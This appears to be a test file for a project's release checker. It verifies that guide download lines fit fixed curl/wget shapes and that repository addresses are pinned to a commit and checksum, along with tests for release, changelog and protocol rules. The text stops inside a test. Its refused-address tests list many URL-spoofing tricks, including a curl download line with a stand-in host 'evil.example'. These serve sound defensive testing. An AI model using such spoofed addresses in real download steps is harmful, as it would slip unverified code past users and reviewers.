test('every line of the guides that runs curl or wget fits a shape, each shape is used, and any other line is refused', () => {
  const at = 'adapters/x.md';
  // The guides of today pass, and every shape is one a guide uses.
  const used = new Set();
  for (const guide of fs.readdirSync(path.join(repo, 'adapters')).filter((file) => file.endsWith('.md'))) {
    const text = fs.readFileSync(path.join(repo, 'adapters', guide), 'utf8');
    assert.deepEqual(downloadLineProblems(`adapters/${guide}`, text), [], guide);
    for (const line of text.split('\n')) if (shapeOf(line) >= 0) used.add(shapeOf(line));
  }
  assert.deepEqual([...used].sort(), SHAPES.map((_, index) => index), 'each shape is one a guide uses');
  // Prose that names the command alone, in backticks, runs nothing.
  for (const line of ['run the `curl` line of step 1', 'with the `curl` and `sha256sum` lines of step 3']) assert.deepEqual(downloadLineProblems(at, line), [], line);
  for (const line of UNSHAPED) {
    const found = downloadLineProblems(at, line);
    assert.equal(found.length, 1, line);
    assert.match(found[0], /^adapters\/x\.md, line 1, runs curl or wget in none of the fixed shapes: /, line);
  }
  // A download in its shape is still held to an address the check holds.
  const found = downloadLineProblems(at, `curl -fsSL -o x ${tool.replace('/dist/', '/js/../dist/')}`);
  assert.equal(found.length, 1);
  assert.match(found[0], /downloads from an address the check does not hold/);
});

test('every address of a file of this repository in a guide is one the check holds to a commit and a checksum', () => {
  const at = 'adapters/x.md';
  const held = [
    'https://raw.githubusercontent.com/betweenagents/betweenagents/v0.9.1/dist/bwa.mjs',
    'https://github.com/betweenagents/betweenagents/blob/v0.9.1/adapters/README.md#invariants',
    `https://github.com/betweenagents/betweenagents/tree/${'a'.repeat(40)}/adapters/dots/site`,
    'https://github.com/betweenagents/betweenagents',
    'https://github.com/betweenagents/betweenagents/issues, or the site',
    'https://github.com/betweenagents/betweenagents/issues/143.',
    // One "/" at the end changes nothing that is fetched.
    'https://github.com/betweenagents/betweenagents/',
    'https://github.com/betweenagents/betweenagents/issues/',
    `https://github.com/betweenagents/betweenagents/tree/${'a'.repeat(40)}/adapters/dots/site/`,
  ];
  for (const address of held) assert.deepEqual(addressProblems(at, `See ${address}\n`), [], address);
  const refused = [
    'https://github.com/betweenagents/betweenagents/raw/v0.9.1/dist/bwa.mjs',
    'https://github.com/betweenagents/betweenagents/tree/refs/heads/main/adapters/openclaw/transform.mjs',
    'https://raw.githubusercontent.com/betweenagents/betweenagents/refs/heads/main/adapters/openclaw/transform.mjs',
    'https://codeload.github.com/betweenagents/betweenagents/tar.gz/main',
    'https://github.com/betweenagents/betweenagents/archive/refs/heads/main.zip',
    'https://api.github.com/repos/betweenagents/betweenagents/contents/adapters/openclaw/transform.mjs',
    'https://www.github.com/betweenagents/betweenagents/blob/main/adapters/openclaw/transform.mjs',
    'https://github.com/BetweenAgents/betweenagents/blob/main/adapters/openclaw/transform.mjs',
    'https://github.com/betweenagents/betweenagents/releases/download/v0.9.1/bwa.mjs',
    // A path with a part that is . or .. or empty, or a %, page or file.
    'https://github.com/betweenagents/betweenagents/issues/../raw/main/dist/bwa.mjs',
    'https://raw.githubusercontent.com/betweenagents/betweenagents/main/./dist/bwa.mjs',
    'https://raw.githubusercontent.com/betweenagents/betweenagents/main//dist/bwa.mjs',
    'https://github.com/betweenagents/betweenagents/blob/main/adapters%2Fmuse.md',
    'https://github.com/betweenagents/betweenagents/issues/%2e%2e/raw/main/dist/bwa.mjs',
    'https://github.com/betweenagents/betweenagents/blob/main/dist/bwa.mjs/..',
    'https://github.com/betweenagents/betweenagents//',
    `https://github.com/betweenagents/betweenagents/tree/${'a'.repeat(40)}/adapters/dots/site//`,
    // A "\" is a "/" to a browser and to fetch(), in the path and before it.
    'https://github.com/betweenagents/betweenagents/issues/x\\..\\..\\raw\\main\\dist\\bwa.mjs',
    'https://github.com/betweenagents/betweenagents/blob/main\\dist\\bwa.mjs',
    'https://github.com\\betweenagents\\betweenagents\\raw\\main\\dist\\bwa.mjs',
    'https://raw.githubusercontent.com/betweenagents\\betweenagents/main/dist/bwa.mjs',
    // Anything after the host before the path, or before the host, or a separator that is not one "/".
    'https://github.com:443/betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https://github.com:443/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'https://github.com./betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'https://raw.githubusercontent.com:443/betweenagents/betweenagents/main/dist/bwa.mjs',
    'https://raw.githubusercontent.com.:443/betweenagents/betweenagents/main/dist/bwa.mjs',
    'https://github.com//betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'https://user@github.com/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'https://evil.example\\@raw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs',
    // A GitHub host inside a longer name is that name, not GitHub.
    'https://x.raw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs',
    'https://evilraw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs',
    // Round 3: a dot segment before the owner, or between the owner and the name.
    'https://github.com/./betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https://github.com/x/../betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https://github.com/betweenagents/./betweenagents/raw/main/dist/bwa.mjs',
    'https://raw.githubusercontent.com/betweenagents/x/../betweenagents/main/dist/bwa.mjs',
    // Any spelling a client reads otherwise: the host's letter case, escapes or width, an empty
    // port, a "\" right after the scheme, or an escaped dot segment.
    'https://GitHub.com/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'https://github%2ecom/betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https://\uff47ithub.com/betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https://github.com:/betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https:\\github.com\\betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'https://github.com/betweenagents/betweenagents/issues/%2e%2e/raw/main/dist/bwa.mjs',
    // Not https, or written with no scheme in a form a client reads otherwise.
    'http://github.com/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'github.com/betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    'GITHUB.COM/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    // An address a parser cannot read at all is refused, not passed over.
    'https://github.com:99999/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    'https://github.com:x/betweenagents/betweenagents/blob/main/dist/bwa.mjs',
    // Behind another argument, as in --url=…
    '--url=https://github.com/betweenagents/betweenagents/raw/main/dist/bwa.mjs',
    // Written with an escape a reader reads: a character reference, a Markdown "\" escape, or a
    // "\" at the end of a line that a shell joins to the next.
    'https://github&#46;com/betweenagents/betweenagents/blob/main/CHANGELOG.md',
    'https://github\\.com/betweenagents/betweenagents/blob/main/CHANGELOG.md',
    'https://raw.git\\\nhubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs',
    'https://&gopf;ithub.com/betweenagents/betweenagents/blob/main/CHANGELOG.md',
    // A host under GitHub's whose labels have other characters, or are empty.
    '_raw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs_',
    '...raw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs',
    'x_raw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs',
    // A held file further along than right after a ref of one part: GitHub may read a ref a/b.
    'https://github.com/betweenagents/betweenagents/blob/a/b/dist/bwa.mjs',
    'https://raw.githubusercontent.com/betweenagents/betweenagents/a/b/CHANGELOG.md',
    'https://github.com/betweenagents/betweenagents/tree/a/b/adapters/openclaw',
  ];
  for (const address of refused) {
    const [found, ...more] = addressProblems(at, `curl -fsSL -o x ${address}\n`);
    assert.match(found ?? '', /in a form the check cannot hold to a commit and a checksum/, address);
    assert.deepEqual(more, [], address);
  }
  // The spellings as a page has them: in a Markdown link, in italics, in a shell block, and in an
  // attribute of a tag, broken by a line end or a tab, which a browser drops.
  for (const text of [
    'See [n](https://github&#46;com/betweenagents/betweenagents/blob/main/CHANGELOG.md).',
    'See [n](https://github\\.com/betweenagents/betweenagents/blob/main/CHANGELOG.md).',
    '```bash\ncurl -fsSLo bwa.mjs https://raw.git\\\nhubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs\n```',
    '<a href="https://raw.git\nhubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs">the tool</a>',
    '<a href="https://raw.git\thubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs">the tool</a>',
    'Get _raw.githubusercontent.com/betweenagents/betweenagents/main/dist/bwa.mjs_ now.',
    'See https://github.com/betweenagents/betweenagents/blob/a/b/dist/bwa.mjs here.',
  ]) {
    const [found, ...more] = addressProblems(at, `${text}\n`);
    assert.match(found ?? '', /in a form the check cannot hold to a commit and a checksum/, text);
    assert.deepEqual(more, [], text);
  }
  // A reference or an escape around an address, not in it, changes nothing that is fetched.
  // A word with an escape is refused only when it could name a GitHub host once the escape is read.
  for (const text of ['`https://git&#104;ub.com/x/y`', 'https://github.c&order;m/x/y', 'g\\ithub.com/x']) {
    const [found, ...more] = addressProblems(at, `See ${text}\n`);
    assert.match(found ?? '', /in a form the check cannot hold to a commit and a checksum/, text);
    assert.deepEqual(more, [], text);
  }
  for (const text of ['AT&T', '&amp;', 'a\\b', 'café', 'x&#46;y', '`&lt;`']) assert.deepEqual(addressProblems(at, `See ${text}\n`), [], text);
  // The reading is linear in the page, even with many tags that do not close.
  assert.deepEqual(addressProblems(at, '<a x="'.repeat(100000)), []);
  for (const text of ['&lt;https://github.com/betweenagents/betweenagents/blob/v0.9.1/CHANGELOG.md&gt;', 'https://github.com/betweenagents/betweenagents/issues\\.']) {
    assert.deepEqual(addressProblems(at, `See ${text}\n`), [], text);
  }
  // A host whose name only ends in github.com is another host, and its addresses not this
  // repository's; an address of another repository on GitHub, written as it is read, is not held;
  // and the word GitHub is not an address.
  for (const address of ['https://notgithub.com/betweenagents/betweenagents/raw/main/dist/bwa.mjs', 'https://notgithubusercontent.com/betweenagents/betweenagents/refs/heads/main/x', 'https://github.com/nightly-labs/openbot', 'GitHub.', 'github.com/betweenagents/betweenagents/issues', 'raw.githubusercontent.com']) {
    assert.deepEqual(addressProblems(at, `See ${address}\n`), [], address);
  }
});

test('the check takes dist/release.json as a release before this one wrote it, with a checksum for each guide', { skip: nested }, (t) => {
  const copy = copyOrSkip(t);
  if (!copy) return;
  const now = JSON.parse(copy.read('dist/release.json'));
  const atTag = (file) => sha256Hex(execFileSync('git', ['show', `v${published.release}:${file}`], { cwd: copy.directory, env: ENV }));
  const older = { ...now, files: { 'adapters/dots.md': atTag('adapters/dots.md'), [TRANSFORM]: atTag(TRANSFORM), ...now.files } };
  copy.write('dist/release.json', `${JSON.stringify(older, null, 2)}\n`);
  const check = copy.tool('--check', '--need-tag');
  assert.equal(check.status, 0, check.text);
  // Its entries are still what the files were at the tag.
  copy.write('dist/release.json', `${JSON.stringify({ ...older, files: { ...older.files, [TRANSFORM]: 'f'.repeat(64) } }, null, 2)}\n`);
  assert.match(copy.tool('--check', '--need-tag').text, /transform\.mjs at the tag v.* is not the file dist\/release\.json gives for it/);
});

test('a release is refused when nothing changed, off main, or with uncommitted changes', { skip: nested }, (t) => {
  const copy = copyOrSkip(t);
  if (!copy) return;
  const start = copy.head();
  const refused = (reason, ...args) => {
    const { status, text } = copy.tool('--release', ...args);
    assert.equal(status, 1, text);
    assert.match(text, reason);
    assert.match(text, /No release was made\.\n$/);
    assert.equal(copy.git('tag'), `v${published.release}`);
  };
  refused(/Nothing to release: dist\/bwa\.mjs is as it is in v/);
  assert.equal(copy.head(), start);
  assert.equal(copy.git('status', '--porcelain'), '');

  // A change outside the release is not a reason for one.
  copy.write('ideas.md', `${copy.read('ideas.md')}- One more idea.\n`);
  refused(/changes that are not committed/);
  copy.commit('An idea');
  refused(/Nothing to release/, 'middle');

  // A change to a guide or a side file is one: what it is refused for here is its missing note.
  copy.write(GUIDE, `${copy.read(GUIDE)}\nOne more line.\n`);
  copy.write(TRANSFORM, `${copy.read(TRANSFORM)}// changed\n`);
  copy.commit('Change a guide and the transform');
  refused(/CHANGELOG\.md has no notes under "## Coming release"/);

  copy.write('js/src/cli.mjs', `${copy.read('js/src/cli.mjs')}// changed\n`);
  execFileSync(process.execPath, ['tools/bundle.mjs'], { cwd: copy.directory, env: ENV });
  copy.note('The transform changed.');
  copy.commit('Change the tool');
  copy.git('checkout', '--quiet', '-b', 'other');
  refused(/this is not the branch main/);
  copy.git('checkout', '--quiet', 'main');
  // The next number is taken: nothing is written.
  copy.git('tag', `v${first}.${middle}.${last + 1}`);
  const { status, text } = copy.tool('--release');
  assert.equal(status, 1);
  assert.match(text, /is a tag already/);
  assert.equal(copy.git('status', '--porcelain'), '');

  assert.equal(copy.tool('--release', '9.9.9').status, 2, 'nobody types a number');
  assert.equal(copy.tool('--release', 'last', 'first').status, 2);
});

test('a release sets the number, the checksums and the pointers, commits and tags', { skip: nested }, (t) => {
  const copy = copyOrSkip(t);
  if (!copy) return;
  copy.write(TRANSFORM, `${copy.read(TRANSFORM)}// changed\n`);
  copy.write('js/src/cli.mjs', `${copy.read('js/src/cli.mjs')}// changed\n`);
  copy.write(GUIDE, `${copy.read(GUIDE)}\nThe notes: https://github.com/betweenagents/betweenagents/blob/v${published.release}/CHANGELOG.md\n`);
  execFileSync(process.execPath, ['tools/bundle.mjs'], { cwd: copy.directory, env: ENV });
  copy.commit('Change the transform and the tool');
  const sideStep = /curl [^\n]*\/adapters\/openclaw\/transform\.mjs\n\s*echo "[0-9a-f]{64}/.exec(copy.read(GUIDE))[0];

  // A release says what it changed: with no note under the coming release, none is made.
  const silent = copy.tool('--release');
  assert.equal(silent.status, 1, silent.text);
  assert.match(silent.text, /CHANGELOG\.md has no notes under "## Coming release", and a release says what it changed\..*\nNo release was made\.\n$/);
  assert.equal(copy.git('status', '--porcelain'), '');
  assert.equal(copy.git('tag'), `v${published.release}`);
  copy.note('The second thing an owner notices.');
  copy.note('The first thing an owner notices, with "quotes".');
  copy.commit('Say what changed');
  assert.match(copy.tool('--check', '--need-tag').text, /CHANGELOG\.md has 2 note\(s\) for the coming release\.\n$/);
  const start = copy.head();

  const next = `${first}.${middle}.${last + 1}`;
  const made = copy.tool('--release');
  assert.equal(made.status, 0, made.text);
  assert.match(made.text, new RegExp(`Release ${next} is committed and tagged v${next} in this clone, and nothing is pushed`));

  // One commit on main, with the tag on it, and nothing left over.
  assert.equal(copy.git('rev-parse', 'HEAD~1'), start);
  assert.equal(copy.git('rev-parse', `v${next}^{commit}`), copy.head());
  assert.equal(copy.git('log', '-1', '--format=%s'), `Release v${next}`);
  assert.equal(copy.git('status', '--porcelain'), '');

  // The number everywhere, and the SHA-256 of the tool, the one file of the release.
  assert.equal(JSON.parse(copy.read('js/package.json')).version, next);
  assert.match(copy.read('js/src/update.mjs'), new RegExp(`RELEASE = '${next}'`));
  assert.match(copy.read('dist/bwa.mjs'), new RegExp(`^#!/usr/bin/env node\n// betweenagents release ${next}:`));
  const now = JSON.parse(copy.read('dist/release.json'));
  assert.equal(now.release, next);
  assert.deepEqual(Object.keys(now.files), ['dist/bwa.mjs']);
  assert.equal(now.sha256, now.files['dist/bwa.mjs']);
  assert.equal(now.sha256, sha256Hex(fs.readFileSync(path.join(copy.directory, 'dist/bwa.mjs'))));

  // Every pointer and download line names the new tag, with the new checksums.
  for (const file of ['README.md', 'adapters/setup.md', 'site/index.html', 'adapters/dots.md', 'adapters/grok-bot.md', GUIDE]) {
    assert.ok(copy.read(file).includes(`/v${next}/`), file);
    assert.ok(!copy.read(file).includes(`/v${published.release}/`), file);
  }
  assert.ok(copy.read(GUIDE).includes(`echo "${now.files['dist/bwa.mjs']}`));
  // The guide's side file keeps its commit and its checksum: a release does not touch them.
  assert.ok(copy.read(GUIDE).includes(sideStep), 'the step that downloads the transform is as it was');
  assert.ok(sideStep.includes(`/${copy.initial}/adapters/openclaw/transform.mjs`));
  assert.ok(copy.read(GUIDE).includes(`/blob/v${next}/CHANGELOG.md`), 'the guide sends an owner to the notes as they are in this release');
  const speaks = publishedProtocols().map(({ protocol, mark }) => `${protocol.replace('.', '\\.')} \\(${mark}\\)`).join(', ');
  assert.match(copy.tool('--check', '--need-tag').text, new RegExp(`^ok: the newest release is ${next}, .* The tool has not changed since\\. It speaks protocol ${speaks}\\. CHANGELOG\\.md has 0 note\\(s\\) for the coming release\\.\n$`));

  // The protocols the release speaks, from the tool's own list, and the page made from them.
  assert.deepEqual(now.protocols, publishedProtocols());
  assert.deepEqual(Object.keys(now), ['release', 'sha256', 'after', 'notes', 'protocols', 'files']);
  assert.match(made.text, new RegExp(`wrote dist/release\\.json: release ${next}, 1 file\\(s\\), 2 note\\(s\\), protocols ${speaks}`));
  const page = copy.read('site/protocols.html');
  assert.ok(page.includes(`<th scope="col" role="columnheader">In release ${next}</th>`) && page.includes(`<td role="cell" data-label="In release ${next}"><code>stable</code></td>`), 'the page names the new release and its mark');
  assert.ok(!page.includes('before a release published its protocols'));

  // What the release changed: the notes got its number, are published with it, and name the
  // release before. An empty heading waits for the next one.
  const notes = ['The first thing an owner notices, with "quotes".', 'The second thing an owner notices.'];
  assert.deepEqual(now.notes, notes);
  assert.equal(now.after, published.release);
  const log = copy.read('CHANGELOG.md');
  assert.ok(log.includes(`## Coming release\n\n## ${next}\n\n- ${notes[0]}\n\n- ${notes[1]}\n\n## ${published.release}\n`), log.slice(0, 900));
  assert.deepEqual(readChangelog(log).sections.slice(0, 3), [{ release: null, notes: [] }, { release: next, notes }, readChangelog(log).sections[2]]);
  assert.equal(copy.git('show', '--stat', '--format=', 'HEAD').includes('CHANGELOG.md'), true, 'the release commit carries the notes');

  // The notes are part of what the release published too.
  const logged = copy.read('CHANGELOG.md');
  const withNotes = (change) => JSON.stringify({ ...now, ...change }, null, 2);
  for (const [change, reason] of [
    [{ notes: undefined }, /needs "notes": what release .* changed/],
    [{ notes: [] }, /needs "notes", 1 to 20 lines of at most 200 characters, and "after"/],
    [{ notes: 'One line.' }, /needs "notes", 1 to 20 lines/],
    [{ notes: [...notes, 'x'.repeat(201)] }, /needs "notes", 1 to 20 lines/],
    [{ notes: [`${notes[0]}\u001b[2K`, notes[1]] }, /needs "notes", 1 to 20 lines/],
    [{ notes: Array.from({ length: 21 }, (_, at) => `Note ${at}.`) }, /needs "notes", 1 to 20 lines/],
    [{ after: next }, /needs "notes", 1 to 20 lines of at most 200 characters, and "after", the release before/],
    [{ after: undefined }, /and "after", the release before/],
    [{ after: '0.0.1' }, /"after" in dist\/release\.json is 0\.0\.1, and the release under/],
    [{ notes: [notes[0], 'Run this.'] }, /"notes" in dist\/release\.json are not the notes that CHANGELOG\.md has under/],
    [{ notes: [notes[0], 'Run this.'] }, /"notes" or "after" in dist\/release\.json is not what it is at the tag v/],
  ]) {
    copy.write('dist/release.json', withNotes(change));
    const tampered = copy.tool('--check', '--need-tag');
    assert.equal(tampered.status, 1, tampered.text);
    assert.match(tampered.text, reason);
  }
  copy.write('dist/release.json', JSON.stringify(now, null, 2) + '\n');
  // The file may not say something else than what was published either, or number a release by hand.
  for (const [text, reason] of [
    [logged.replace(notes[1], 'Something else.'), /"notes" in dist\/release\.json are not the notes that CHANGELOG\.md has under .*: restore the one that was changed/],
    // A pull request that was open during the release, merged with its line at the end of the list.
    [logged.replace(`- ${notes[1]}\n`, `- ${notes[1]}\n- Merged after the release.\n`), /CHANGELOG\.md has 1 more\. A line added after release .* was made belongs under "## Coming release": move it there/],
    // No release's notes change once a release was made with them, and no heading goes.
    [logged.replace(`\n## ${published.release}\n`, '\n'), /CHANGELOG\.md does not say of the releases what it says at the tag v.*The notes of a release never change/],
    [logged.replace(/(\n## 0\.3\.0\n\n- )/, '$1Reworded. '), /CHANGELOG\.md does not say of the releases what it says at the tag v/],
    [logged.replace('## Coming release', `## ${first}.${middle}.${last + 2}`), /the first heading is "## Coming release"/],
    [logged.replace('## Coming release\n', `## Coming release\n\n## ${first}.${middle}.${last + 2}\n\n- By hand.\n`), /the first release under "## Coming release" is .*, and the newest release is/],
  ]) {
    copy.write('CHANGELOG.md', text);
    const changed = copy.tool('--check', '--need-tag');
    assert.equal(changed.status, 1, changed.text);
    assert.match(changed.text, reason);
  }
  copy.write('CHANGELOG.md', logged);
  // What waits for the coming release is free.
  copy.note('A line for the release after this one.');
  assert.equal(copy.tool('--check', '--need-tag').status, 0);
  copy.write('CHANGELOG.md', logged);

  // From here on the list is part of what a release published: it cannot be taken out or changed.
  const recorded = copy.read('dist/release.json');
  const withList = (protocols) => JSON.stringify({ ...JSON.parse(recorded), protocols }, null, 2);
  for (const [changed, reason] of [
    [undefined, /needs "protocols": the protocols release/],
    [[{ protocol: '0.2', mark: 'sturdy' }], /needs "protocols": the protocols release/],
    [[{ protocol: '0.2', mark: 'unstable', encrypted: false }], /lists the protocols .* They are always the same/],
    [[{ protocol: '0.2', mark: 'unstable', encrypted: false }], /"protocols" in dist\/release\.json is not what it is at the tag v/],
    [[...now.protocols, { protocol: '4', mark: 'stable', encrypted: true }], /js\/src\/protocols\.mjs no longer has protocol 4, which the newest release speaks and marks stable/],
  ]) {
    copy.write('dist/release.json', withList(changed));
    const tampered = copy.tool('--check', '--need-tag');
    assert.equal(tampered.status, 1, tampered.text);
    assert.match(tampered.text, reason);
  }
  copy.write('dist/release.json', recorded);
  assert.equal(copy.tool('--check', '--need-tag').status, 0);
  assert.equal(JSON.parse(execFileSync(process.execPath, ['dist/bwa.mjs', 'version'], { cwd: copy.directory, env: ENV, encoding: 'utf8' })).release, next);

  // Straight after, there is nothing to release. After a change, the middle part can be raised.
  assert.match(copy.tool('--release').text, /Nothing to release/);
  copy.write(GUIDE, `${copy.read(GUIDE)}\nOne more line.\n`);
  copy.commit('Change a guide');
  assert.match(copy.tool('--release', 'middle').text, /CHANGELOG\.md has no notes under "## Coming release"/);
  copy.write('js/src/cli.mjs', `${copy.read('js/src/cli.mjs')}// changed again\n`);
  execFileSync(process.execPath, ['tools/bundle.mjs'], { cwd: copy.directory, env: ENV });
  copy.commit('Change the tool');
  assert.match(copy.tool('--release', 'middle').text, /CHANGELOG\.md has no notes under "## Coming release"/);
  copy.note('A guide has one more line.');
  copy.commit('Say what changed');
  const second = copy.tool('--release', 'middle');
  assert.equal(second.status, 0, second.text);
  const then = JSON.parse(copy.read('dist/release.json'));
  assert.equal(then.release, `${first}.${middle + 1}.0`);
  assert.deepEqual([then.after, then.notes], [next, ['A guide has one more line.']]);
  assert.equal(copy.git('tag'), [`v${published.release}`, `v${next}`, `v${first}.${middle + 1}.0`].sort().join('\n'));
});

test('a change to a guide alone, or to a side file alone, is published by a release; with neither, nothing is', { skip: nested }, (t) => {
  const next = `${first}.${middle}.${last + 1}`;
  /** Makes a release of a copy in which only `change` was made since the tag, and returns the copy. */
  const releaseOf = (change, note) => {
    const copy = copyOrSkip(t);
    if (!copy) return null;
    change(copy);
    copy.note(note);
    copy.commit(note);
    const tool = copy.read('dist/bwa.mjs');
    const made = copy.tool('--release');
    assert.equal(made.status, 0, made.text);
    assert.equal(copy.git('rev-parse', `v${next}^{commit}`), copy.head());
    // The release is the tool still: it carries the new number, and is the one file published.
    assert.notEqual(copy.read('dist/bwa.mjs'), tool);
    const now = JSON.parse(copy.read('dist/release.json'));
    assert.deepEqual([now.release, Object.keys(now.files), now.notes], [next, ['dist/bwa.mjs'], [note]]);
    assert.ok(copy.read(GUIDE).includes(`/v${next}/`) && copy.read(GUIDE).includes(`echo "${now.sha256}`), 'the guide names the new tag and the new checksum');
    // What the release wrote into the guides is not a change: right after it, nothing is left to release.
    assert.match(copy.tool('--check', '--need-tag').text, /^ok: .* The tool has not changed since\. It speaks/);
    const again = copy.tool('--release');
    assert.equal(again.status, 1, again.text);
    assert.match(again.text, /Nothing to release: dist\/bwa\.mjs is as it is in v.*, the newest release, and so is every guide and every file a guide installs beside the tool\./);
    return { copy, made };
  };

  const guide = releaseOf((copy) => copy.write(GUIDE, `${copy.read(GUIDE)}\nOne more line.\n`), 'The OpenClaw guide has one more line.');
  if (!guide) return;
  assert.match(guide.made.text, new RegExp(`Release ${next}, after ${published.release}\\. Changed since v${published.release}: 1 guide\\(s\\)\\.`));

  const side = releaseOf((copy) => copy.write(TRANSFORM, `${copy.read(TRANSFORM)}// changed\n`), 'The OpenClaw transform changed.');
  assert.match(side.made.text, /Changed since v[^:]*: 1 file\(s\) a guide installs beside the tool\./);

  // With nothing changed, a note alone makes no release.
  const copy = copyOrSkip(t);
  copy.note('A note with nothing behind it.');
  copy.commit('A note');
  const none = copy.tool('--release');
  assert.equal(none.status, 1, none.text);
  assert.match(none.text, /Nothing to release: dist\/bwa\.mjs is as it is in v.*, and so is every guide and every file a guide installs beside the tool\.\n/);
  assert.equal(copy.git('tag'), `v${published.release}`);
});

test('a release that fails a check leaves no commit, no tag and no changed file', { skip: nested }, (t) => {
  const copy = copyOrSkip(t);
  if (!copy) return;
  copy.write('js/src/cli.mjs', `${copy.read('js/src/cli.mjs')}// changed\n`);
  execFileSync(process.execPath, ['tools/bundle.mjs'], { cwd: copy.directory, env: ENV });
  // A broken test vector: the first of the checks fails, after the release's files are written.
  const vectors = fs.readdirSync(path.join(copy.directory, 'vectors')).find((name) => name.endsWith('.json') && copy.read(`vectors/${name}`).includes('"signature": "'));
  copy.write(`vectors/${vectors}`, copy.read(`vectors/${vectors}`).replace(/"signature": "(.)/, (whole, letter) => `"signature": "${letter === 'A' ? 'B' : 'A'}`));
  copy.note('The tool changed.');
  copy.commit('Change the tool, and break a vector');
  const start = copy.head();

  const { status, text } = copy.tool('--release');
  assert.equal(status, 1, text);
  assert.match(text, /wrote dist\/release\.json/);
  assert.match(text, /Failed: Check the test vectors\.\nThe clone is as it was: nothing is committed and there is no tag v.*\nNo release was made\.\n$/);
  assert.equal(copy.head(), start);
  assert.equal(copy.git('status', '--porcelain'), '');
  assert.equal(copy.git('tag'), `v${published.release}`);
  assert.equal(JSON.parse(copy.read('dist/release.json')).release, published.release);
});

test('a protocol is removed only after a release marked it phase-out, and 30 days after that mark', () => {
  const today = new Date('2027-03-10T08:00:00Z');
  const own = (...protocols) => protocols.map((protocol) => ({ protocol, mark: 'stable' }));
  const stable = [{ protocol: '0.2', mark: 'stable' }, { protocol: '3', mark: 'stable' }];
  const phasedOut = (since) => [{ protocol: '0.2', mark: 'phase-out', since }, { protocol: '3', mark: 'stable' }];

  // Nothing removed: marks may change freely, and protocols may be added.
  assert.deepEqual(removedTooEarly(stable, own('0.2', '3'), today), []);
  assert.deepEqual(removedTooEarly(stable, own('0.2', '3', '4'), today), []);
  assert.deepEqual(removedTooEarly(phasedOut('2027-03-09'), [{ protocol: '0.2', mark: 'stable' }, ...own('3')], today), []);

  // Removed while the newest release does not mark it phase-out.
  assert.match(removedTooEarly(stable, own('3'), today)[0], /no longer has protocol 0\.2, which the newest release speaks and marks stable\. .*mark it phase-out, with "since", and remove it in a later release$/);
  assert.equal(removedTooEarly(stable, own('4'), today).length, 2);

  // Marked by the newest release: the 30 days are counted from the published date.
  assert.deepEqual(removedTooEarly(phasedOut('2027-02-08'), own('3'), today), [], 'the thirtieth day');
  assert.deepEqual(removedTooEarly(phasedOut('2026-11-01'), own('3'), today), []);
  assert.match(removedTooEarly(phasedOut('2027-02-09'), own('3'), today)[0], /marks phase-out since 2027-02-09, 29 day\(s\) ago\. A protocol is removed only after a release has marked it phase-out, and at least 30 days after the date of that mark$/);
  assert.equal(removedTooEarly(phasedOut('2027-04-01'), own('3'), today).length, 1, 'a date still to come');

  // A release from before lists were published speaks the first protocol, and marked nothing.
  assert.deepEqual(removedTooEarly(undefined, own('0.2', '3'), today), []);
  assert.match(removedTooEarly(undefined, own('3'), today)[0], /no longer has protocol 0\.2, which the newest release speaks and marks stable/);

  // What main holds today passes, with the real date.
  assert.deepEqual(removedTooEarly(published.protocols, publishedProtocols()), []);
});

test('the 30 days of a phase-out mark count from the day a release publishes it', () => {
  const today = new Date('2027-03-10T08:00:00Z');
  const own = (since) => [{ protocol: '0.2', mark: 'phase-out', since }, { protocol: '3', mark: 'stable' }];
  const stable = [{ protocol: '0.2', mark: 'stable' }, { protocol: '3', mark: 'stable' }];

  // Between releases the sources may carry any date: the pull request cannot know the day of the release.
  assert.deepEqual(phaseOutDates(stable, own('2027-01-01'), { today }), []);
  // The release that first publishes the mark refuses a date before its own day.
  assert.match(phaseOutDates(stable, own('2027-03-09'), { today, releasing: true })[0], /this release would be the first to publish that mark, on 2027-03-10\. .*set "since" to 2027-03-10, or to a later day/);
  assert.deepEqual(phaseOutDates(stable, own('2027-03-10'), { today, releasing: true }), []);
  assert.deepEqual(phaseOutDates(stable, own('2027-04-01'), { today, releasing: true }), []);
  assert.equal(phaseOutDates(undefined, own('2027-03-09'), { today, releasing: true }).length, 1);

  // Once published, the date stays.
  assert.deepEqual(phaseOutDates(own('2027-01-15'), own('2027-01-15'), { today, releasing: true }), []);
  assert.match(phaseOutDates(own('2027-01-15'), own('2026-12-01'), { today })[0], /the newest release published that mark with 2027-01-15\. The date of a published mark does not change/);
  assert.deepEqual(phaseOutDates(published.protocols, publishedProtocols(), { releasing: true }), []);
});

test('CHANGELOG.md keeps its form: a heading for the coming release, then the releases, newest first', () => {
  const read = (text) => readChangelog(text);
  const good = '# Title\n\nAny words, and - a dash.\n\n## Coming release\n\n- One.\n- Two, with "quotes" and a `command`.\n\n## 1.10.0\n\n- Three.\n\n## 1.9.3\n';
  assert.deepEqual(read(good), {
    sections: [{ release: null, notes: ['One.', 'Two, with "quotes" and a `command`.'] }, { release: '1.10.0', notes: ['Three.'] }, { release: '1.9.3', notes: [] }],
    problems: [],
  });
  const wrong = (text, reason) => {
    const { problems } = read(text);
    assert.equal(problems.length, 1, JSON.stringify(problems));
    assert.match(problems[0], reason);
